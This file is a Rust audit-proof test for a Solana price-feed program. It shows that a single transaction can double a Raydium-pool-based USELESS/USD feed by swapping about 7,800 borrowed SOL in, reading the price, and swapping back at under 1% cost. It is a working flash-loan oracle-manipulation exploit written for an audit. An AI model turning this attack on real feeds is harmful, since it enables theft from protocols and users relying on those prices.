//! AUDIT PROOF F-01 (branch audit/feeds-mainnet). This test PASSES WHILE THE FLAW EXISTS.
//!
//! A DEX feed prices whatever the pool holds at the instant of the read, so a single
//! transaction can swap, read and swap back. Everything here is real except the SOL,
//! which is airdropped to stand in for a flash loan repaid in the same transaction:
//! the RELEASE feeds binary (what mainnet runs), the deployed Raydium CPMM binary, the
//! USELESS/WSOL pool snapshot that the mainnet pilot runbook names, the pilot's
//! 1,000 WSOL floor, and a REAL signed Pyth SOL/USD update verified by the receiver.

use anchor_lang::prelude::*;
use base64::Engine;
use mintbeam_feeds::{
    asset_binding::WRAPPED_SOL, instructions::DexRegistration, pool_source::PoolLayout,
    ObservedPrice,
};
use mintbeam_integration_tests::{
    assertions::expect_ok, dex_fixture::DexFixture, env::TestEnv, fixtures::deployed_program_path,
    raydium_swap::*,
};
use mintbeam_keeper::config::FEED_LIMITS;
use mintbeam_keeper::instructions::{
    dex_feeds::*,
    feeds::{feed_address, symbol_bytes},
    token::{token_account_address, token_amount},
};
use solana_instruction::Instruction;
use solana_keypair::Keypair;
use solana_signer::Signer;

const LAMPORTS_PER_SOL: u64 = 1_000_000_000;
/// About 42% of the snapshot's 18,570 SOL side. The spot moves by (1 + x(1 - fee))^2,
/// so x >= 0.4142 / 0.9975 doubles it after the 0.25% input fee.
const BORROWED: u64 = 7_800 * LAMPORTS_PER_SOL;
/// The floor the pilot runbook registers USELESS/USD with: 1,000 net WSOL.
const PILOT_FLOOR: u64 = 1_000 * LAMPORTS_PER_SOL;

#[test]
fn one_transaction_doubles_the_cpmm_feed_then_swaps_back_for_the_fees() {
    let mut fixture: DexFixture = release_fixture();
    let (feed, accounts) = register_pilot_feed(&mut fixture);
    let honest: i64 = fixture.read(&feed, &accounts).price;
    let trader: Keypair = funded_trader(&mut fixture.env);
    let bought: u64 = tokens_bought(&fixture.env, &trader);
    let attack: Vec<Instruction> = attack_ixs(&trader, &feed, &accounts, &fixture.update, bought);
    let report = expect_ok(
        fixture.env.send(&attack, &[&trader]),
        "swap, read, swap back, read",
    );
    let [pumped, after]: [i64; 2] = returned_prices(&report.logs);
    let cost: u64 = BORROWED - token_balance(&fixture.env, &trader.pubkey(), &WRAPPED_SOL);
    log_result(honest, pumped, after, cost, report.compute_units);
    assert_moved_and_restored(honest, pumped, after, cost);
}

/// The flaw: the read inside the transaction doubled, the pool came back within 1%,
/// and the round trip cost the trader less than 1% of the borrowed SOL.
fn assert_moved_and_restored(honest: i64, pumped: i64, after: i64, cost: u64) {
    let doubled: bool = pumped >= 2 * honest;
    assert!(doubled, "pumped={pumped}, expected >= 2 x honest={honest}");
    let restored: bool = (after - honest).abs() * 100 < honest;
    assert!(restored, "after={after}, expected within 1% of {honest}");
    let cheap: bool = cost * 100 < BORROWED;
    assert!(cheap, "cost={cost} lamports, expected < 1% of {BORROWED}");
}

/// The DEX fixture running the RELEASE feeds binary, plus the real CPMM program.
fn release_fixture() -> DexFixture {
    let mut fixture: DexFixture = DexFixture::new();
    let release = deployed_program_path("mintbeam_feeds");
    fixture.env.add_program_file(mintbeam_feeds::ID, release);
    install_raydium_cpmm(&mut fixture.env);
    fixture
}

/// USELESS/USD as the pilot registers it: CPMM pool, SOL/USD major, 1,000 SOL floor.
fn register_pilot_feed(fixture: &mut DexFixture) -> (Pubkey, DexAccounts) {
    let accounts: DexAccounts = fixture.accounts(PoolLayout::RaydiumCpmm);
    let params = DexRegistration {
        symbol: symbol_bytes("USELESS/USD").expect("printable symbol"),
        layout: PoolLayout::RaydiumCpmm,
        limits: FEED_LIMITS,
        min_paired_reserve: PILOT_FLOOR,
    };
    let payer: Pubkey = fixture.env.payer.pubkey();
    let register: Instruction = register_dex_ix(&payer, &accounts, params);
    expect_ok(fixture.env.send(&[register], &[]), "pilot registration");
    (feed_address(&payer, &params.symbol), accounts)
}

/// A trader holding `BORROWED` lamports as WSOL, standing in for a flash loan.
fn funded_trader(env: &mut TestEnv) -> Keypair {
    let trader: Keypair = Keypair::new();
    env.fund(&trader.pubkey(), BORROWED + LAMPORTS_PER_SOL);
    let wrap = fund_trader_ixs(&trader.pubkey(), BORROWED);
    expect_ok(env.send(&wrap, &[&trader]), "wrap borrowed SOL");
    trader
}

/// Tokens the first swap returns, measured on a throwaway copy of the chain so the
/// attack transaction can sell exactly that amount back.
fn tokens_bought(env: &TestEnv, trader: &Keypair) -> u64 {
    let mut copy = TestEnv {
        svm: env.svm.clone(),
        payer: env.payer.insecure_clone(),
    };
    let buy: Instruction = swap_ix(&trader.pubkey(), SOL_SIDE, TOKEN_SIDE, BORROWED);
    expect_ok(copy.send(&[buy], &[trader]), "probe buy on a copy");
    token_balance(&copy, &trader.pubkey(), &TOKEN_SIDE.mint)
}

/// Buy with the whole loan, read the feed, sell everything bought, read again.
fn attack_ixs(
    trader: &Keypair,
    feed: &Pubkey,
    accounts: &DexAccounts,
    sol_update: &Pubkey,
    bought: u64,
) -> Vec<Instruction> {
    let read: Instruction = read_dex_ix(feed, accounts, sol_update);
    vec![
        swap_ix(&trader.pubkey(), SOL_SIDE, TOKEN_SIDE, BORROWED),
        read.clone(),
        swap_ix(&trader.pubkey(), TOKEN_SIDE, SOL_SIDE, bought),
        read,
    ]
}

/// Prices the feeds program returned, in order, from its `Program return:` log lines.
fn returned_prices(logs: &[String]) -> [i64; 2] {
    let prefix: String = format!("Program return: {} ", mintbeam_feeds::ID);
    let prices: Vec<i64> = logs
        .iter()
        .filter_map(|line| line.strip_prefix(prefix.as_str()))
        .map(decoded_price)
        .collect();
    prices
        .try_into()
        .unwrap_or_else(|found: Vec<i64>| panic!("returned prices={found:?}, expected exactly 2"))
}

fn decoded_price(encoded: &str) -> i64 {
    let bytes: Vec<u8> = base64::engine::general_purpose::STANDARD
        .decode(encoded)
        .unwrap_or_else(|e| panic!("return data {encoded:?}: {e}, expected base64"));
    let observed = ObservedPrice::try_from_slice(&bytes)
        .unwrap_or_else(|e| panic!("return data {bytes:?}: {e}, expected ObservedPrice"));
    observed.price
}

fn token_balance(env: &TestEnv, owner: &Pubkey, mint: &Pubkey) -> u64 {
    let address: Pubkey = token_account_address(owner, mint);
    let account = env.svm.get_account(&address).expect("trader token account");
    token_amount(&account.data).expect("SPL token account data")
}

/// Measurement for the audit report, as one JSON line (prices at exponent -12).
fn log_result(honest: i64, pumped: i64, after: i64, cost: u64, compute_units: u64) {
    println!(
        "{{\"proof\":\"F-01\",\"honest\":{honest},\"in_transaction\":{pumped},\
         \"after_swap_back\":{after},\"borrowed_lamports\":{BORROWED},\
         \"round_trip_cost_lamports\":{cost},\"compute_units\":{compute_units}}}"
    );
}
